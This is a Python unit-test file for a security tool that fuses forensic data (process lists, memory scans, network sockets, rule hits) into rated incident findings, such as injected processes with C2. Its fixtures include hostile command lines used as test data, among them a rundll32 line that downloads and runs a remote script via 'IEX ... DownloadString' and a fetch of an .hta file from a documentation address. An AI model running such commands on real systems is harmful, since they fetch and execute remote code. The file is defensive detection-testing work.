"""C2 and indicators (rules audit batch 2).

The incident: an injected Outlook with a generic shellcode rule, and every public
address an "ioc", made "Injected process with C2 ... beaconing", critical, for Outlook
talking to its mail service. Each case below goes mapper -> correlate.assemble at the
new-case floor (medium) unless it tests a helper: the benign look-alike must stop
over-claiming, the attack shape must still be found.
"""
import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
for _p in (os.path.join(ROOT, "tests"), os.path.join(ROOT, "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import correlate, keys, store  # noqa: E402
from services.fusion.mappers.agentic import map_agentic  # noqa: E402
from services.fusion.mappers.memory import map_memory  # noqa: E402
from services.fusion.mappers.timesketch import map_timesketch  # noqa: E402
from services.fusion.schema import Entity, FusionGraph  # noqa: E402

T0, T1 = "2026-05-01T08:00:00Z", "2026-05-01T08:30:00Z"
NET = "Windows.Network.Netstat"
HAY = "Windows.Hayabusa.Rules"


def _graph(collected=None, memory=None, floor="medium"):
    contribs = []
    if collected:
        contribs.append(map_agentic(store._filter_supported(collected), run_id="r1"))
    if memory:
        contribs.append(map_memory(memory, run_id="r2", asset="asset:mem1", hostname="MEM1"))
    return correlate.assemble("t", contribs, ["r1"], min_severity=floor)


def _fuse(collected=None, memory=None, floor="medium"):
    return _graph(collected, memory, floor).findings


def _about(findings, pid):
    return [f for f in findings if f"({pid})" in f.title]


def _host(i):
    return {"_client_id": f"C.{i}", "_hostname": f"PC{i}"}


def _proc(pid, name, exe, host=1, ct=T0, **extra):
    r = {"Pid": pid, "Ppid": 4, "Name": name, "Exe": exe, "CommandLine": exe, "CreateTime": ct, **_host(host)}
    r.update(extra)
    return r


def _malfind(pid, name, rule, hexheader=None, host=1, prot="xrw"):
    r = {"ProcessName": name, "Pid": pid, "Protection": prot, "CreateTime": T0,
         "YaraHit": [{"Rule": rule}], "SectionSize": 241664, **_host(host)}
    if hexheader:
        r["HexHeader"] = hexheader
    return r


def _sock(pid, name, raddr, status="ESTAB", lport=50000, rport=443, ts=T1, host=1, laddr="10.0.0.5"):
    return {"Pid": pid, "Name": name, "Family": "IPv4", "Type": "TCP", "Status": status,
            "Laddr.IP": laddr, "Laddr.Port": lport, "Raddr.IP": raddr, "Raddr.Port": rport,
            "Timestamp": ts, **_host(host)}


def _mem(pslist, malfind=(), netscan=(), cmdline=()):
    plugins = {"windows.pslist.PsList": list(pslist), "windows.malfind.Malfind": list(malfind),
               "windows.netscan.NetScan": list(netscan), "windows.cmdline.CmdLine": list(cmdline)}
    return {"plugins": plugins, "yara": [], "host": "MEM1"}


def _fleet(n=10):
    """n-1 other hosts, so the case has a fleet in which rarity means something."""
    return [_proc(700, "explorer.exe", r"C:\Windows\explorer.exe", host=i) for i in range(2, n + 1)]


class ClassifyIndicator(unittest.TestCase):                       # N3, N4, N5
    def test_shapes(self):
        for v, want in (("100.64.1.5", None), ("198.18.0.1", None), ("192.0.0.8", None),
                        ("10.1.2.3", None), ("fe80::1", None), ("::1", None), ("::ffff:10.1.2.3", None),
                        ("2a00:1450:4001::1", "ip"), ("::ffff:52.1.2.3", "ip"), ("203.0.113.7", "ip"),
                        ("300.1.2.3", None), ("report.pdf", None), ("www.microsoft.com", None),
                        ("x.azureedge.net", "domain"), ("evil.example", None), ("evil-domain.net", "domain"), ("a" * 64, "hash")):
            self.assertEqual(want, keys.classify_indicator(v), v)

    def test_a_mapped_v4_address_is_one_ioc(self):
        self.assertEqual(keys.ioc_id("ip", "52.1.2.3"), keys.ioc_id("ip", "::ffff:52.1.2.3"))


class FlaggedIndicator(unittest.TestCase):                         # N1, N6
    def _ioc(self, anomaly=1, flags=(), artifact=NET, kind="ip", n=1):
        return Entity(id="ioc:ip:x", type="ioc", label="x", anomaly=anomaly, flags=list(flags),
                      attrs={"ioc_kind": kind, "artifact": artifact, "_assets": [f"a{i}" for i in range(n)]})

    def test_a_seen_address_is_not_flagged(self):
        self.assertIsNone(keys.is_flagged_indicator(self._ioc()))
        self.assertIsNone(keys.is_flagged_indicator(self._ioc(anomaly=0)))     # a detection's target IP

    def test_named_by_a_detection_or_intel(self):
        self.assertEqual("a detection", keys.is_flagged_indicator(self._ioc(flags=["detection"])))
        self.assertEqual("threat intelligence", keys.is_flagged_indicator(self._ioc(flags=["intel"])))
        self.assertTrue(keys.is_flagged_indicator(self._ioc(anomaly=10)))

    def test_a_visit_is_never_flagged_by_its_category(self):
        self.assertIsNone(keys.is_flagged_indicator(
            self._ioc(anomaly=40, artifact="DetectRaptor.Windows.Detection.Webhistory", kind="domain")))

    def test_the_sources_that_name_an_address_set_the_flag(self):            # batch 6 item 11
        from services.fusion.mappers.agentic import _thor_finding
        from services.fusion.mappers.external import map_external

        def flags(level, line=False):
            if line:
                import json
                d = {"time": T0, "hostname": "h", "level": level, "module": "ProcessCheck",
                     "message": "Malicious connection", "score": 90, "remote_ip": "203.0.113.50",
                     "reason_1": "C2 address match", "log_version": "v1.0.0"}
                self.assertEqual(["203.0.113.50"], _thor_finding(json.dumps(d))["ips"])
                ents, _ = map_agentic({"Generic.Scanner.ThorZIP/ThorResultsJson": [
                    {"Line": json.dumps(d), **_host(1)}]}, run_id="r")
            else:
                ents, _ = map_external({"External.edr": [{"n": {"ts": T0, "host": "PC1", "dst_ip": "203.0.113.50",
                                                               "severity": level, "rule": "C2 beacon"}}]},
                                       run_id="r", data_type="edr", label="x")
            return [e.flags for e in ents if e.id == "ioc:ip:203.0.113.50"]
        self.assertEqual([["detection"]], flags("high"))
        self.assertEqual([[]], flags("medium"))
        self.assertEqual([["detection"]], flags("Alert", line=True))
        self.assertEqual([[]], flags("Warning", line=True))

    def test_rarity_counts_only_in_a_large_fleet(self):
        self.assertTrue(keys.is_flagged_indicator(self._ioc(), 1, 69))
        self.assertIsNone(keys.is_flagged_indicator(self._ioc(), 1, 7))          # every address is rare there
        self.assertIsNone(keys.is_flagged_indicator(self._ioc(), 30, 69))


class TimesketchExtraction(unittest.TestCase):                     # N2
    def _iocs(self, row):
        ents, _ = map_timesketch([row], run_id="r", asset="asset:endpoint:C.1", hostname="PC1")
        return sorted(e.label for e in ents if e.type == "ioc")

    def test_versions_oids_and_guids_are_not_indicators(self):
        msg = ("Loaded assembly System.Core, Version=4.0.0.0, Culture=neutral "
               "{6ba7b810-9dad-11d1-80b4-00c04fd430c8} OID 1.3.6.1.4.1.311.10.3.3 "
               "6ba7b8109dad11d180b400c04fd430c8")
        self.assertEqual([], self._iocs({"datetime": T0, "message": msg}))

    def test_named_fields_and_named_hashes_still_are(self):
        h = "ab" * 32
        self.assertEqual(sorted(["203.0.113.7", "2001:4860::8888", h]), self._iocs(
            {"datetime": T0, "message": f"downloaded, sha256: {h}", "dst_ip": "203.0.113.7",
             "src_ip": "2001:4860::8888"}))


class InjectionTiers(unittest.TestCase):                          # P1-P5, P8, N6, N8
    def _outlook(self, status="ESTAB"):
        return {"Windows.System.Pslist": [_proc(2040, "OUTLOOK.EXE", r"C:\Program Files\Office\OUTLOOK.EXE")],
                "Windows.Detection.Malfind": [_malfind(2040, "OUTLOOK.EXE", "shellcode_get_eip")],
                NET: [_sock(2040, "OUTLOOK.EXE", "52.97.146.162", status=status)]}

    def test_outlook_with_a_generic_rule_and_a_cloud_socket_is_medium(self):      # D1
        for status in ("ESTAB", "TIME_WAIT", "CLOSE_WAIT"):
            (f,) = _about(_fuse(self._outlook(status)), 2040)
            self.assertEqual("medium", f.severity, status)
            self.assertTrue(f.title.startswith("Executable private memory matching a generic rule"), f.title)
            self.assertNotIn("C2", f.title)
            self.assertNotIn("beaconing", f.summary)
            self.assertNotIn("T1071", f.mitre)

    def test_a_helper_with_the_jit_programs_own_region_is_medium_too(self):
        # A non-JIT helper process with the very region (rule and size) an Office program has.
        d = self._outlook()
        d["Windows.System.Pslist"].append(_proc(2050, "helper.exe", r"C:\Program Files\Office\helper.exe"))
        d["Windows.Detection.Malfind"].append(_malfind(2050, "helper.exe", "shellcode_get_eip"))
        self.assertEqual(["medium"], [f.severity for f in _about(_fuse(d), 2050)])
        d["Windows.Detection.Malfind"][-1]["SectionSize"] = 4096                    # another region shape
        self.assertEqual(["high"], [f.severity for f in _about(_fuse(d), 2050)])

    def _rundll(self, *, status="ESTAB", ts=T1, lport=50000, listen=False, fleet=10, raddr="198.51.100.9"):
        data = {"Windows.System.Pslist": [_proc(3300, "rundll32.exe", r"C:\Windows\System32\rundll32.exe")]
                + _fleet(fleet),
                "Windows.Detection.Malfind": [_malfind(3300, "rundll32.exe", "suspicious", hexheader="4d 5a")],
                NET: [_sock(3300, "rundll32.exe", raddr, status=status, ts=ts, lport=lport)]}
        if listen:
            data[NET].append(_sock(3300, "rundll32.exe", "0.0.0.0", status="LISTEN", lport=lport, rport=0,
                                   laddr="0.0.0.0"))
        return data

    def _named(self, level="high", raddr="198.51.100.9"):
        """A Hayabusa rule at `level` naming the address (batch 6 item 11)."""
        return [{"Title": "Network Connection To A Known Bad Address", "Level": level, "Channel": "Sysmon",
                 "EID": 3, "Computer": "PC1", "Timestamp": T1, "RecordID": 9,
                 "Details": f"Proc: C:\\Windows\\System32\\rundll32.exe ¦ TgtIP: {raddr} ¦ TgtPort: 443",
                 **_host(1)}]

    def test_pe_image_and_a_named_address_on_a_live_socket_is_c2(self):
        d = self._rundll()
        d[HAY] = self._named()
        (f,) = _about(_fuse(d), 3300)
        self.assertEqual(("critical", "Injected process with C2 — rundll32.exe (3300) on PC1"), (f.severity, f.title))
        self.assertIn("T1071", f.mitre)
        self.assertIn("198.51.100.9 (a detection)", f.summary)
        self.assertNotIn("beaconing", f.summary)

    def test_a_merely_rare_address_is_an_unusual_connection_not_c2(self):     # batch 6 item 3
        (f,) = _about(_fuse(self._rundll()), 3300)
        self.assertEqual(("high", "rundll32.exe (3300) with injected memory has an unusual connection to "
                                  "198.51.100.9 on PC1"), (f.severity, f.title))
        self.assertIn("contacted from only 1 of the 10 hosts", f.summary)
        d = self._rundll()
        d[HAY] = self._named(level="medium")         # a medium rule naming it is no verdict
        self.assertEqual(["high"], [f.severity for f in _about(_fuse(d), 3300)])

    def test_a_generic_rule_is_no_family_and_metadata_is(self):                 # batch 6 item 3
        d = self._rundll()
        d[HAY] = self._named()
        d["Windows.Detection.Malfind"] = [_malfind(3300, "rundll32.exe", "suspicious")]   # no MZ
        (f,) = _about(_fuse(d), 3300)
        self.assertEqual("high", f.severity)
        self.assertNotIn("C2", f.title)
        d["Windows.Detection.Malfind"][0]["YaraHit"] = [{"Rule": "mem_rule_x", "Meta": {"malware_family": "FamX"}}]
        self.assertEqual(["critical"], [f.severity for f in _about(_fuse(d), 3300)])

    def test_rx_memory_and_a_lookalike_region_are_not_a_runtime(self):          # batch 6 item 4
        d = {"Windows.System.Pslist": [_proc(3300, "rundll32.exe", r"C:\Windows\System32\rundll32.exe")],
             "Windows.Detection.Malfind": [_malfind(3300, "rundll32.exe", "shellcode_get_eip", prot="xr")],
             NET: [_sock(3300, "rundll32.exe", "198.51.100.9")]}
        (f,) = _about(_fuse(d), 3300)
        self.assertEqual("high", f.severity)
        self.assertIn("with injected memory connects to", f.title)
        # The same stager in Excel and rundll32: one injector, not Excel's runtime.
        d = {"Windows.System.Pslist": [_proc(2040, "EXCEL.EXE", r"C:\Program Files\Office\EXCEL.EXE"),
                                       _proc(3300, "rundll32.exe", r"C:\Windows\System32\rundll32.exe")],
             "Windows.Detection.Malfind": [_malfind(2040, "EXCEL.EXE", "shellcode_get_eip"),
                                           _malfind(3300, "rundll32.exe", "shellcode_get_eip")]}
        self.assertEqual(["high"], [f.severity for f in _about(_fuse(d), 3300)])
        self.assertEqual(["medium"], [f.severity for f in _about(_fuse(d), 2040)])

    def test_a_script_host_with_a_rare_live_connection_is_high(self):          # batch 6 item 4
        ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        d = {"Windows.System.Pslist": [_proc(3300, "powershell.exe", ps)] + _fleet(10),
             "Windows.Detection.Malfind": [_malfind(3300, "powershell.exe", "shellcode_get_eip")],
             NET: [_sock(3300, "powershell.exe", "198.51.100.9")]}
        (f,) = _about(_fuse(d), 3300)
        self.assertEqual("high", f.severity)
        self.assertIn("connects to 198.51.100.9", f.title)
        d["Windows.System.Pslist"] = d["Windows.System.Pslist"][:1]          # a small case: nothing is rare
        (f,) = _about(_fuse(d), 3300)
        self.assertEqual("medium", f.severity)
        self.assertTrue(f.lowered_by)                 # a counterweight: kept past any floor

    def test_the_same_in_a_small_case_is_high_not_c2(self):
        (f,) = _about(_fuse(self._rundll(fleet=1)), 3300)
        self.assertEqual("high", f.severity)
        self.assertIn("with injected memory connects to 198.51.100.9", f.title)

    def test_closed_inbound_and_older_sockets_are_not_c2(self):
        for kw in ({"status": "TIME_WAIT"}, {"status": "CLOSE_WAIT"}, {"listen": True, "lport": 4444},
                   {"ts": "2026-05-01T07:00:00Z"}):          # opened before the process: a reused PID
            fs = _about(_fuse(self._rundll(**kw)), 3300)
            self.assertTrue(fs, kw)
            self.assertFalse([f for f in fs if f.severity == "critical" or "C2" in f.title], kw)

    def test_netstat_listed_before_pslist_still_links(self):                    # P15
        d = self._rundll()
        d = {NET: d[NET], HAY: self._named(), "Windows.Detection.Malfind": d["Windows.Detection.Malfind"],
             "Windows.System.Pslist": d["Windows.System.Pslist"]}
        self.assertEqual(["critical"], [f.severity for f in _about(_fuse(d), 3300)])

    def test_a_rwx_word_in_a_command_line_is_not_injection(self):              # P3 / D4
        fs = _fuse({"Windows.System.Pslist": [_proc(77, "bash.exe", r"C:\Tools\bash.exe",
                                                    CommandLine="bash.exe -c 'chmod -R u+rwx /opt/build'")]})
        self.assertFalse([f for f in fs if "injection" in f.title.lower() or "private memory" in f.title])

    def test_memory_execute_read_region_is_medium_and_names_no_invented_protection(self):   # P4 / P8
        mem = _mem([{"PID": 2040, "PPID": 4, "ImageFileName": "OUTLOOK.EXE", "CreateTime": T0}],
                   malfind=[{"PID": 2040, "Process": "OUTLOOK.EXE", "Protection": "PAGE_EXECUTE_READ"}])
        (f,) = _about(_fuse(memory=mem), 2040)
        self.assertEqual("medium", f.severity)
        self.assertIn("PAGE_EXECUTE_READ", f.summary)
        self.assertNotIn("READWRITE", f.summary)


class PeImageInPrivateMemory(unittest.TestCase):                  # M1
    def test_mz_in_a_malfind_region_is_high(self):
        fs = _fuse({"Windows.System.Pslist": [_proc(3300, "rundll32.exe", r"C:\Windows\System32\rundll32.exe")],
                    "Windows.Detection.Malfind": [_malfind(3300, "rundll32.exe", "suspicious", hexheader="4d 5a")]})
        (f,) = _about(fs, 3300)                      # one row: the injection row is folded in
        self.assertEqual(("high", "Executable PE image in private memory — rundll32.exe (3300) on PC1"),
                         (f.severity, f.title))
        self.assertTrue(f.aliases)

    def test_vol3_mz_note_is_high_and_no_mz_is_not(self):
        mem = _mem([{"PID": 900, "PPID": 4, "ImageFileName": "svchost.exe", "CreateTime": T0}],
                   malfind=[{"PID": 900, "Process": "svchost.exe", "Protection": "PAGE_EXECUTE_READWRITE",
                             "Notes": "MZ header"}])
        self.assertTrue([f for f in _fuse(memory=mem) if f.title.startswith("Executable PE image")])
        mem["plugins"]["windows.malfind.Malfind"][0]["Notes"] = "PE header"   # Vol3: a function prologue
        self.assertFalse([f for f in _fuse(memory=mem) if f.title.startswith("Executable PE image")])


class PipeTitles(unittest.TestCase):                              # P23, P26
    def _data(self, injected):
        d = {"DetectRaptor.Windows.Detection.NamedPipes": [{
            "PipeName": "SearchTextHarvester", "Detection": "C2 profile: sample.profile", "ProcPid": 5100,
            "ProcName": "SearchIndexer.exe", "Exe": r"C:\Windows\System32\SearchIndexer.exe", "CreateTime": T1,
            **_host(1)}]}
        if injected:
            d["Windows.Detection.Malfind"] = [_malfind(5100, "SearchIndexer.exe", "win_beacon_family_auto")]
        return d

    def test_a_pipe_name_match_is_named_as_such(self):
        (f,) = [f for f in _fuse(self._data(False)) if f.title.startswith("Named pipe")]
        self.assertEqual("Named pipe matches a public C2 profile name: SearchTextHarvester "
                         r"(held by C:\Windows\System32\SearchIndexer.exe) on PC1", f.title)
        self.assertEqual("medium", f.severity)       # lowered: an OS program at its own path

    def test_raised_when_the_holder_is_injected(self):
        (f,) = [f for f in _fuse(self._data(True)) if f.title.startswith("Named pipe")]
        self.assertEqual("high", f.severity)
        self.assertIsNone(f.lowered_by)


class SharedIndicator(unittest.TestCase):                          # X6
    def _row(self, flags=(), anomaly=1):
        g = FusionGraph(case_id="t")
        for h in ("A", "B"):
            g.upsert(Entity(id=f"asset:endpoint:{h}", type="asset", label=h))
        g.upsert(Entity(id="ioc:ip:203.0.113.7", type="ioc", label="203.0.113.7", anomaly=anomaly,
                        flags=list(flags), attrs={"ioc_kind": "ip", "artifact": NET,
                                                  "_assets": ["asset:endpoint:A", "asset:endpoint:B"]}))
        correlate._cross_host_findings(g)
        (f,) = [f for f in g.findings if f.kind == "cross_host"]
        return f

    def test_a_plain_address_on_two_hosts_is_low_and_not_c2(self):
        f = self._row()
        self.assertEqual(("low", "Address 203.0.113.7 contacted from 2 hosts"), (f.severity, f.title))
        self.assertNotIn("T1071", f.mitre)

    def test_a_flagged_indicator_on_two_hosts_is_high(self):
        f = self._row(flags=["detection"])
        self.assertEqual(("high", "Indicator 203.0.113.7 (flagged by a detection) seen on 2 hosts"),
                         (f.severity, f.title))
        self.assertIn("T1071", f.mitre)


class NetstatIngest(unittest.TestCase):                           # P33, P34, N7
    def test_windows_netstat_is_fused(self):
        kept = store._filter_supported({NET: [{}], "Windows.Network.NetstatEnriched/Netstat": [{}],
                                        "Windows.System.Services": [{}]})
        self.assertEqual({NET, "Windows.Network.NetstatEnriched/Netstat"}, set(kept))

    def test_a_vol3_netscan_row_links_its_address(self):
        mem = _mem([{"PID": 3300, "PPID": 4, "ImageFileName": "rundll32.exe", "CreateTime": T0}],
                   netscan=[{"Offset": 1, "Proto": "TCPv4", "LocalAddr": "10.0.0.5", "LocalPort": 50000,
                             "ForeignAddr": "198.51.100.9", "ForeignPort": 443, "State": "ESTABLISHED",
                             "PID": 3300, "Owner": "rundll32.exe", "Created": T1}])
        g = _graph(memory=mem, floor="informational")
        self.assertIn("ioc:ip:198.51.100.9", g.entities)
        (nc,) = [e for e in g.by_type("netconn")]
        self.assertEqual(("ESTABLISHED", "198.51.100.9"), (nc.attrs["state"], nc.attrs["raddr"]))


class LolbinConnection(unittest.TestCase):                        # M8 (identity missing rule 7)
    def _data(self, status="ESTAB", hosts=(1,), name="rundll32.exe", raddr="198.51.100.9"):
        d = {"Windows.System.Pslist": [], NET: []}
        for h in hosts:
            d["Windows.System.Pslist"].append(_proc(4100, name, "C:\\Windows\\System32\\" + name, host=h))
            d[NET].append(_sock(4100, name, raddr, status=status, host=h))
        return d

    def test_rundll32_with_an_outbound_public_connection_is_medium(self):
        # A socket alone is medium: msbuild/certutil restoring packages hold one too.
        (f,) = [f for f in _fuse(self._data()) if f.title.startswith("rundll32.exe holds an outbound")]
        self.assertEqual("medium", f.severity)
        self.assertIn("T1218", f.mitre)
        self.assertNotIn("C2", f.title)

    def test_a_fetching_command_or_a_rare_destination_makes_it_high(self):
        d = self._data()
        d["Windows.System.Pslist"][0]["CommandLine"] = "rundll32.exe url.dll,OpenURL http://198.51.100.9/a.hta"
        (f,) = [f for f in _fuse(d) if f.title.startswith("rundll32.exe holds an outbound")]
        self.assertEqual("high", f.severity)
        d = self._data()
        d["Windows.System.Pslist"] += _fleet(12)          # one host of 12 reaches it: rare
        (f,) = [f for f in _fuse(d) if f.title.startswith("rundll32.exe holds an outbound")]
        self.assertEqual("high", f.severity)
        self.assertIn("flagged", f.summary)

    def test_the_same_program_and_address_on_three_hosts_is_low(self):
        # lowered, so still there at a new case's medium floor (batch 6 item 2); started on three
        # days -- the same pushed to three hosts at once keeps its rating (round 6)
        d = self._data(hosts=(1, 2, 3))
        for i, p in enumerate(d["Windows.System.Pslist"]):
            p["CreateTime"] = f"2026-04-2{7 + i}T08:00:00Z"
        fs = [f for f in _fuse(d) if "holds an outbound" in f.title]
        self.assertEqual(3, len(fs))
        self.assertEqual({("low", "common-destination")}, {(f.severity, f.lowered_by["rule"]) for f in fs})

    def test_a_named_destination_is_judged_on_its_own(self):                    # batch 6 item 2
        d = self._data(hosts=(1, 2, 3))
        d[NET].append(_sock(4100, "rundll32.exe", "203.0.113.66", lport=50001))
        d[HAY] = [{"Title": "Connection To A Known Bad Address", "Level": "high", "Channel": "Sysmon", "EID": 3,
                   "Computer": "PC1", "Timestamp": T1, "RecordID": 5,
                   "Details": "Proc: C:\\Windows\\System32\\rundll32.exe ¦ TgtIP: 203.0.113.66", **_host(1)}]
        (f,) = [f for f in _fuse(d) if f.title.startswith("rundll32.exe holds an outbound") and "PC1" in f.title]
        self.assertEqual("high", f.severity)
        self.assertIn("to 203.0.113.66", f.title)
        self.assertIn("flagged (a detection)", f.summary)
        # a command that downloads and runs code also outweighs prevalence
        d = self._data(hosts=(1, 2, 3))
        d["Windows.System.Pslist"][0]["CommandLine"] = (
            "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\";"
            "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a')")
        (f,) = [f for f in _fuse(d) if f.title.startswith("rundll32.exe holds an outbound") and "PC1" in f.title]
        self.assertEqual("high", f.severity)

    def test_a_closed_socket_or_an_ordinary_program_is_quiet(self):
        self.assertFalse([f for f in _fuse(self._data(status="TIME_WAIT")) if "holds an outbound" in f.title])
        self.assertFalse([f for f in _fuse(self._data(name="svchost.exe")) if "holds an outbound" in f.title])


class ListeningFromUserFolder(unittest.TestCase):                 # M10 (identity missing rule 9)
    def _data(self, exe, laddr="0.0.0.0", **extra):
        return {"Windows.System.Pslist": [_proc(5200, "agent.exe", exe, **extra)],
                NET: [_sock(5200, "agent.exe", laddr, status="LISTEN", lport=4444, rport=0, laddr=laddr)]}

    def _rows(self, data, floor="medium"):
        return [f for f in _fuse(data, floor=floor) if "listens on" in f.title]

    def test_a_listener_in_a_user_folder_is_medium_and_unsigned_is_high(self):
        (f,) = self._rows(self._data(r"C:\Users\Public\agent.exe"))
        self.assertEqual("medium", f.severity)
        (f,) = self._rows(self._data(r"C:\Users\Public\agent.exe",
                                     Authenticode={"Trusted": "untrusted"}))
        self.assertEqual("high", f.severity)

    def test_loopback_only_is_low_and_program_files_is_quiet(self):
        (f,) = self._rows(self._data(r"C:\Users\a\AppData\Local\x\agent.exe", laddr="127.0.0.1"))
        self.assertEqual("low", f.severity)
        self.assertTrue(f.lowered_by)                 # kept past the medium floor (batch 6 item 2)
        self.assertEqual([], self._rows(self._data(r"C:\Program Files\Vendor\agent.exe"), "low"))

    def test_a_memory_listener_is_judged_by_its_command_line(self):
        mem = _mem([{"PID": 5200, "PPID": 4, "ImageFileName": "agent.exe", "CreateTime": T0}],
                   cmdline=[{"PID": 5200, "Process": "agent.exe",
                             "Args": r"C:\Users\bob\AppData\Roaming\agent.exe -p 4444"}],
                   netscan=[{"Proto": "TCPv4", "LocalAddr": "0.0.0.0", "LocalPort": 4444, "ForeignAddr": "*",
                             "ForeignPort": 0, "State": "LISTENING", "PID": 5200, "Owner": "agent.exe"}])
        (f,) = [f for f in _fuse(memory=mem) if "listens on" in f.title]
        self.assertEqual("medium", f.severity)


if __name__ == "__main__":
    unittest.main()
